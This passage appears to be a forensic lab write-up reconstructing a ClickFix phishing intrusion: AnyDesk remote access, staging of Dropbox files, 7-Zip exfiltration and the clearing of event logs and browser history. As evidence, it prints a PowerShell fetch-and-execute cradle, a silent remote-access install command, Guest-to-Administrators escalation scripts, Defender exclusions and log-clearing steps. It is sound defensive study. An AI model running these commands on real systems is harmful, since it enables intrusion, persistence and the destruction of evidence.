Reason: The threat actor's compression activity produced the file `office.7z`, confirmed via multiple independent artifacts: the `7zr.exe` Prefetch file listing `C:\Users\patricia\Downloads\OFFICE.7Z` among its referenced files, and `file_transfer_trace.txt`'s AnyDesk upload record showing `start`/`finish` events for `'office.7z'` (`~148.77 KiB`) at `2026-05-31 18:48 UTC`. This generic, innocuous filename was deliberately chosen to blend in with routine "Microsoft Office" related traffic rather than reveal the sensitive government-project content actually staged inside it.

```powershell
# 35633-15_file_transfer_trace.txt.bin from MFT resident files
File Manager	2026-05-31, 18:48	start 	upload  	'office.7z' (~0 B out of 148.77 KiB)
File Manager	2026-05-31, 18:48	finish	upload  	'office.7z' (~148.77 KiB out of 148.77 KiB)
```

# Exfiltration

Q14- The threat actor transferred the compressed file back to their machine via the remote desktop application. When was the transfer completed and what was the total file size?

Answer: `2026-05-31 18:48`, `148.77 KiB`

Reason: AnyDesk's recovered `file_transfer_trace.txt` (MFT record `35633-15`) recorded the completion of the `office.7z` upload with a `finish` entry reading `'office.7z' (~148.77 KiB out of 148.77 KiB)`, timestamped 2026-05-31 18:48 UTC, confirming the full archive transferred successfully to the threat actor's machine over the active AnyDesk session (connected since `18:28 UTC`). This marks the completion of the exfiltration stage, immediately preceding the wave of anti-forensic event-log clearing that began at `18:57 UTC`. 

The working window is: `18:28 UTC` (AnyDesk `Incoming` connection per `connection_trace.txt`) through `18:48 UTC` (`office.7z` upload `finish` per `file_transfer_trace.txt`), bookended by two independently-recovered timestamps.

# Defense Evasion

Q15- After exfiltrating the file, the threat actor deleted both the compression utility and the compressed file from the system. When did this occur?

Answer: `2026-05-31 18:49`

Reason: `$UsnJrnl` records show the threat actor deleted both artifacts of the exfiltration within the same minute, immediately after the `office.7z` upload completed at `18:48 UTC`. `7zr.exe` shows a `RenameOldName` event at `2026-05-31 18:49:00 UTC`, and `office.7z` shows its own `RenameOldName` event two seconds later at `2026-05-31 18:49:02 UTC`, both entries in `C:\Users\patricia\Downloads\ (MFT parent entry \104972`), consistent with Windows' typical delete sequence of renaming a file away from its original name immediately before the final `FileDelete` operation. This confirms the compression utility and its output archive were both deleted at 2026-05-31 18:49 UTC, one minute after exfiltration completed, closing out the collection/exfiltration phase before the attacker moved on to clearing event logs at `18:57 UTC`.

```powershell
Line	Tag	Update Timestamp	Parent Path	Name	Extension	Entry Number	Sequence Number	Parent Entry Number	Parent Sequence Number	Update Sequence Number	Update Reasons	File Attributes	Source File
356249	Unchecked	2026-05-31 18:49:00		7zr.exe	.exe	349773	4	104972	1	592857736	RenameOldName	Archive	C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\$Extend\$J
```

Q16- The threat actor then opened the Windows Event Viewer and manually cleared several logs. How many logs were cleared and which was the second log to be cleared? (answer as filename)

Answer: 3, `Windows PowerShell.evtx`

Reason: Following the exfiltration cleanup, the threat actor manually cleared 3 event logs through the Windows Event Viewer GUI, each generating its own `EventID 104` ("Log clear") meta-event in `System.evtx` via the `Microsoft-Windows-Eventlog` provider: `System` at `2026-05-31 18:57:35 UTC`, `Windows PowerShell` at `2026-05-31 18:57:59 UTC`, and `Microsoft-Windows-Windows Defender/Operational` at `2026-05-31 19:00:26 UTC`. This is distinct from the earlier scripted `wevtutil cl` sweep executed via the obfuscated PowerShell download cradle (which additionally cleared `Security`, `Application`, and `Microsoft-Windows-PowerShell/Operational`), indicating the attacker returned to manually clear these three specific logs through the GUI as a final cleanup pass, targeting exactly the logs most likely to reveal their post-exfiltration activity (system state changes, PowerShell command history, and the Defender detection of the AnyDesk installer). The second log cleared in this sequence was `Windows PowerShell.evtx`, at `2026-05-31 18:57:59 UTC`.

```powershell
Type :		Information
Date :		5/31/2026
Time :		6:57:35 PM
Event :		104
Source :		Microsoft-Windows-Eventlog
Category :	Log clear

The following information was included with the event:
patricia
DESKTOP-T3S0MT2
System

4736
4503599627371587

Type :		Information
Date :		5/31/2026
Time :		6:57:59 PM
Event :		104
Source :		Microsoft-Windows-Eventlog
Category :	Log clear

The following information was included with the event:
patricia
DESKTOP-T3S0MT2
Windows PowerShell

4736
4503599627371587

Type :		Information
Date :		5/31/2026
Time :		7:00:26 PM
Event :		104
Source :		Microsoft-Windows-Eventlog
Category :	Log clear

The following information was included with the event:
patricia
DESKTOP-T3S0MT2
Microsoft-Windows-Windows Defender/Operational

4736
4503599627371587
```

Q17- The threat actor also cleared the browser download history and the visited history of the malicious site. Provide the timestamp for each deletion.

Answer: `2026-05-31 18:47:09`, `2026-05-31 18:48:03`

Reason: Chromium's Site Engagement Service, stored within Brave's `Preferences` JSON file, independently tracks per-page `last_modified` engagement timestamps for internal `chrome://` pages, and proved to be the artifact that survived where `History`/`History-journal` analysis could not. The `chrome://downloads/,*` engagement entry shows a `last_modified` value of `13424726829888050` (WebKit epoch), converting to 2026-05-31 18:47:09 UTC, marking when the threat actor navigated to the Downloads page and cleared the `7zr.exe` download entry. The `chrome://history/,*` entry shows `last_modified` `13424726883091588`, converting to 2026-05-31 18:48:03 UTC, marking when they navigated to the History page and removed the visit to the malicious `telemetry.windows-diagnostics.net` ClickFix page. Both actions occurred within the same minute, immediately following the `office.7z` upload completion at `18:48 UTC`, as the final piece of browser-side cleanup before the attacker moved on to clearing Windows Event Logs.

```powershell
# C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\Users\patricia\AppData\Local\BraveSoftware\Brave-Browser\User Data\Default\Preferences

"chrome://downloads/,*": {
  "last_modified": "13424726829888050",
  "setting": {
    "lastEngagementTime": 13424726829888028,
    "lastShortcutLaunchTime": 0.0,
    "pointsAddedToday": 3.6,
    "rawScore": 3.6
  }
},
"chrome://history/,*": {
  "last_modified": "13424726883091588",
  "setting": {
    "lastEngagementTime": 13424726883091572,
    "lastShortcutLaunchTime": 0.0,
    "pointsAddedToday": 4.2,
    "rawScore": 4.2
  }
}
```

# Command and Control

Q18- When was the remote session terminated?

Answer: `2026-05-31 19:00`

Reason: AnyDesk's own `connection_trace.txt` (`C:\ProgramData\AnyDesk\connection_trace.txt`), the log specifically dedicated to recording connection/session state, shows its final write via $UsnJrnl at 2026-05-31 19:00 UTC, after which no further activity was logged to that file. This is distinct from the generic heartbeat writes seen in `ad.trace` (application-level, continuing to `19:10:15`) and `ad_svc.trace` (service-level, continuing to `19:15:04`), both of which persist independently of any specific active session since the underlying AnyDesk service keeps running and logging status regardless of connection state. Because `connection_trace.txt` only receives writes tied to actual connection events, its cessation at `19:00 UTC` marks the precise moment the threat actor's remote session with the victim machine was terminated.

```powershell
# $J log
Line	Tag	Update Timestamp	Name	Extension	Entry Number	Sequence Number	Parent Entry Number	Parent Sequence Number	Update Sequence Number	Update Reasons	File Attributes	Source File
362054	Unchecked	2026-05-31 19:15:04	ad_svc.trace	.trace	334451	4	334438	2	593596208	DataExtend|Close	Archive|NotContentIndexed	C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\$Extend\$J
359340	Unchecked	2026-05-31 19:00:50	ad_svc.trace	.trace	334451	4	334438	2	593259384	DataExtend	Archive|NotContentIndexed	C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\$Extend\$J
357749	Unchecked	2026-05-31 18:56:44	ad_svc.trace	.trace	334451	4	334438	2	593068272	DataExtend|Close	Archive|NotContentIndexed	C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\$Extend\$J
350578	Unchecked	2026-05-31 18:26:57	ad_svc.trace	.trace	334451	4	334438	2	592181472	DataExtend	Archive|NotContentIndexed	C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\$Extend\$J
272341	Unchecked	2026-05-31 17:56:44	ad_svc.trace	.trace	334451	4	334438	2	584538480	DataExtend|Close	Archive|NotContentIndexed	C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\$Extend\$J
261631	Unchecked	2026-05-31 17:26:52	ad_svc.trace	.trace	334451	4	334438	2	583247384	DataExtend	Archive|NotContentIndexed	C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\$Extend\$J
175146	Unchecked	2026-05-31 16:56:44	ad_svc.trace	.trace	334451	4	334438	2	575693784	DataExtend|FileCreate|Close	Archive|NotContentIndexed	C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\$Extend\$J
164299	Unchecked	2026-05-31 16:32:59	ad_svc.trace	.trace	334451	4	334438	2	574354712	DataExtend|FileCreate	Archive|NotContentIndexed	C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\$Extend\$J
164298	Unchecked	2026-05-31 16:32:59	ad_svc.trace	.trace	334451	4	334438	2	574354624	FileCreate	Archive|NotContentIndexed	C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\$Extend\$J
```

Q19- Determine the session length of the threat actor's remote session in minutes.

Answer: 32

Reason: The threat actor's remote session ran from 18:28 UTC (the `Incoming` connection recorded in `connection_trace.txt`, Q8) to 19:00 UTC (the same file's final write before session-related logging stopped, Q18), a total duration of 32 minutes. Within that window the attacker enabled and privilege-escalated the Guest account, browsed and force-synced 35 confidential files from Patricia's Dropbox-synced project folders, downloaded and used `7zr.exe` to compress them into `office.7z`, exfiltrated the archive back over the AnyDesk connection, and began covering their tracks by deleting local artifacts and clearing event logs before disconnecting.

```powershell
Session start:  2026-05-31 18:28 UTC
Session end:    2026-05-31 19:00 UTC
Session length: 32 minutes
Source: connection_trace.txt (AnyDesk connection log)
```

# Attack Chain

| Time (UTC) | Stage | Detail | MITRE |
| --- | --- | --- | --- |
| 2026-05-31 (time unrecoverable) | Initial Access | Patricia visited a ClickFix-style phishing page at `hxxp://telemetry.windows-diagnostics.net/` impersonating Microsoft 365, pasted and ran an attacker-supplied command after repeated popup prompts. | T1204.004, T1566.002 |
| 2026-05-31 16:31:51 | Execution | Obfuscated, self-respawning PowerShell download cradle executed, fetching a remote script from a GitHub Gist (`iex (iwr '...herewego').Content`) entirely in memory. | T1059.001, T1105, T1027 |
| 2026-05-31 16:32:29 | Persistence / Privilege Escalation | Guest account (RID `501`) enabled. | T1078.001, T1098 |
| 2026-05-31 16:32:32-48 | Execution | `cmd.exe /c C:\ProgramData\AnyDesk.exe --install ... --start-with-win --silent` executed as PID `6068`, flagged by Defender (`Behavior:Win32/SuspAnydesk.A`). | T1059.003, T1219 |
| 2026-05-31 16:32:59 | Persistence | AnyDesk installed and registered for boot persistence; firewall rules auto-created `16:33:00`. | T1219, T1547.001 |
| 2026-05-31 ~16:32-16:33 | Persistence | Logon/logoff scripts (`6F6E.bat`/`6F6666.bat`) assigned to Guest via local Group Policy, toggling Guest into/out of Administrators on each logon/logoff. | T1037.001, T1098 |
| 2026-05-31 ~16:33 | Defense Evasion | Defender path/process exclusions added (`C:\Users\Public`, `C:\Temp`, `C:\Windows\Temp`, `powershell.exe`, `cmd.exe`). | T1562.001 |
| 2026-05-31 16:33:26 - 19:00:26 | Defense Evasion | 6 total event logs cleared across two waves: scripted `wevtutil cl` sweep (`Security`, `System`, `Application`, `Windows PowerShell`, `PowerShell/Operational`, `Defender/Operational`) then a manual Event Viewer pass re-clearing `System`, `Windows PowerShell`, `Defender/Operational`. | T1070.001 |
| 2026-05-31 18:28 | Command and Control | Threat actor connected via AnyDesk (password auth) while Patricia was away; remote ID `1567778598`, victim ID `1711782363` (exfiltrated to `hxxp://cdn.windows-update.net/`). | T1219, T1041 |
| 2026-05-31 18:32:58 | Discovery | `LYNX_Budget_Allocation_FY2026_CONFIDENTIAL.xlsx` opened from Dropbox-synced `Work\Projects\LYNX_GovProject`. | T1083, T1005 |
| 2026-05-31 18:39:26 | Collection | `7zr.exe` downloaded from `https://www.7-zip.org/download.html` (browser history since deleted). | T1105 |
| 2026-05-31 18:42-18:45 | Collection | `7zr.exe` executed 4x; 35 cloud-only Dropbox files force-synced to local disk. | T1560.001, T1074 |
| 2026-05-31 18:48 | Exfiltration | `office.7z` (148.77 KiB) uploaded to attacker over the AnyDesk session. | T1041, T1567 |
| 2026-05-31 18:47:09 - 18:49:02 | Defense Evasion | Browser download-history and malicious-site visited-history entries cleared; `7zr.exe` and `office.7z` deleted from `Downloads`. | T1070.004, T1070.001 |
| 2026-05-31 19:00 | Command and Control | Remote session terminated (`connection_trace.txt` final write); total session length 32 minutes. | T1219 |

## Attack Tree

```powershell
[ClickFix phishing]  hxxp://telemetry.windows-diagnostics.net/ ← Microsoft 365 impersonation
    └── pasted command executed
        └── obfuscated PowerShell download cradle (16:31:51)
            └── iex (iwr gist.githubusercontent.com/.../herewego).Content
                ├── [Persistence] Guest (RID 501) enabled (16:32:29)
                │   └── logon/logoff scripts → C:\Windows\Temp\6F6E.bat / 6F6666.bat
                │       └── net localgroup administrators Guest /add|/delete  ← self-cleaning privesc
                ├── [Persistence] AnyDesk.exe installed silently (16:32:59)
                │   └── PID 6068, cmd.exe /c AnyDesk.exe --install --start-with-win --silent
                │       └── Defender: Behavior:Win32/SuspAnydesk.A (allowed, then removed)
                ├── [Defense Evasion] Defender exclusions: Public/Temp/Windows\Temp, powershell.exe, cmd.exe
                └── [Defense Evasion] wevtutil cl x6 (Security 16:33:26 → Defender/Operational 19:00:26)

[Command and Control]  AnyDesk incoming session, 18:28 → 19:00 UTC (32 min)  ← attacker → victim
    ID: attacker 1567778598, victim 1711782363 (exfil'd to hxxp://cdn.windows-update.net/)
    ├── [Discovery] LYNX_Budget_Allocation_FY2026_CONFIDENTIAL.xlsx opened (18:32:58)
    ├── [Collection] 7zr.exe downloaded (hxxps://www.7-zip.org/download.html, 18:39:26)
    │   └── 4x execution (18:42-18:45) → 35 files force-synced from Dropbox\Work\*
    │       └── office.7z created (148.77 KiB)
    ├── [Exfiltration] office.7z uploaded via AnyDesk (finish 18:48)
    └── [Defense Evasion] final cleanup
        ├── 7zr.exe + office.7z deleted (18:49)
        ├── download history + malicious-site history cleared (18:47:09 / 18:48:03)
        └── System/PowerShell/Defender logs manually cleared (18:57:35-19:00:26)
```

# Artifacts

| Category | Type | Value |
| --- | --- | --- |
| Initial Access | Phishing URL | `hxxp://telemetry.windows-diagnostics.net/` |
|  | Impersonated brand | Microsoft 365 |
|  | Recovery source | `visited_links` table (Brave `History`) |
| Persistence | RMM tool | AnyDesk 9.7.4, `C:\ProgramData\AnyDesk\AnyDesk.exe` |
|  | Install PID | `6068` |
|  | Install command | `cmd.exe /c C:\ProgramData\AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --silent` |
|  | Escalated account | Guest, RID `501` |
|  | Logon script | `C:\Windows\Temp\6F6E.bat` → `net localgroup administrators Guest /add` |
|  | Logoff script | `C:\Windows\Temp\6F6666.bat` → `net localgroup administrators Guest /delete` |
| Defense Evasion | Defender path exclusions | `C:\Users\Public`, `C:\Temp`, `C:\Windows\Temp` |
|  | Defender process exclusions | `powershell.exe`, `cmd.exe` |
|  | Log-clearing delivery | `hxxps://gist.githubusercontent.com/ChickenLoner/bf1fcc9872e7d3a7d7df22713e86daf5/raw/.../herewego` |
|  | Logs cleared | `Security.evtx`, `System.evtx`, `Application.evtx`, `Windows PowerShell.evtx`, `Microsoft-Windows-PowerShell%4Operational.evtx`, `Microsoft-Windows-Windows Defender%4Operational.evtx` |
| Command and Control | Remote-access channel | AnyDesk, session `2026-05-31 18:28`-`19:00 UTC` (32 min) |
|  | Threat actor AnyDesk ID | `1567778598` |
|  | Victim AnyDesk ID | `1711782363` |
|  | ID exfil endpoint | `hxxp://cdn.windows-update.net/?id=1711782363` |
| Discovery | Opened file | `LYNX_Budget_Allocation_FY2026_CONFIDENTIAL.xlsx` |
|  | Cloud sync service | Dropbox (`C:\Users\patricia\Dropbox\Work\`) |
| Collection | Compression tool | `7zr.exe`, downloaded from `hxxps://http://www.7-zip.org/download.html\` |
|  | Output archive | `office.7z` (148.77 KiB) |
|  | Force-synced files | 35 `.docx`/`.xlsx` files, `Dropbox\Work*` |
| Exfiltration | Transfer completion | `2026-05-31 18:48 UTC`, 148.77 KiB via AnyDesk |
| Host | Victim hostname | `DESKTOP-T3S0MT2` |
|  | Victim account | `patricia` ([patricia_wowza@outlook.com](mailto:patricia_wowza@outlook.com)) |

# Lab Insights

- Deletion isn't erasure, it's relocation. Nearly every "cleared" artifact in this lab, the phishing URL, the AnyDesk connection log, the persistence scripts, the download/history entries, survived somewhere the attacker didn't think to check: `visited_links` (a CSS-rendering side table, not "history"), resident $MFT $DATA attributes for small deleted files, and Chromium's Site Engagement Service inside `Preferences` (built for autocomplete ranking, not browsing history). The pattern held so consistently that "where does this app/OS feature quietly duplicate data for an unrelated purpose" became the single most productive question of the investigation.
- Cloud-sync placeholders break intuitive assumptions about "opened" vs. "downloaded." The `ReparsePoint` NTFS attribute on a Dropbox Files-On-Demand placeholder does not clear when the file is hydrated with real content, confirmed empirically against a file we knew for a fact had been opened. Distinguishing genuinely force-synced files from merely-enumerated ones required a completely different signal (`$FILE_NAME` creation timestamp plus MFTECmd's `Copied` heuristic), a reminder that filesystem attributes don't always mean what their name implies, especially once a third-party cloud client is involved.
- Not everything the attacker's own script did was verifiable, or even successful. The recovered log-clearing script targeted 7 logs; only 6 were actually cleared, one target channel was disabled by default and the command silently failed. A recovered script tells you intent, not necessarily outcome, and every claimed action deserves independent corroboration against the target system's actual state.
- "Session terminated" required picking the right log among several plausible ones. AnyDesk writes to at least three separate trace files at different scopes (connection-level, application-level, service-level), and only the connection-scoped one stops updating when a specific session ends, the other two are heartbeat logs tied to the service's lifetime, not any one session. Several wrong answers came from treating heartbeat cessation as equivalent to session termination before isolating which log was actually scoped to the thing being asked about.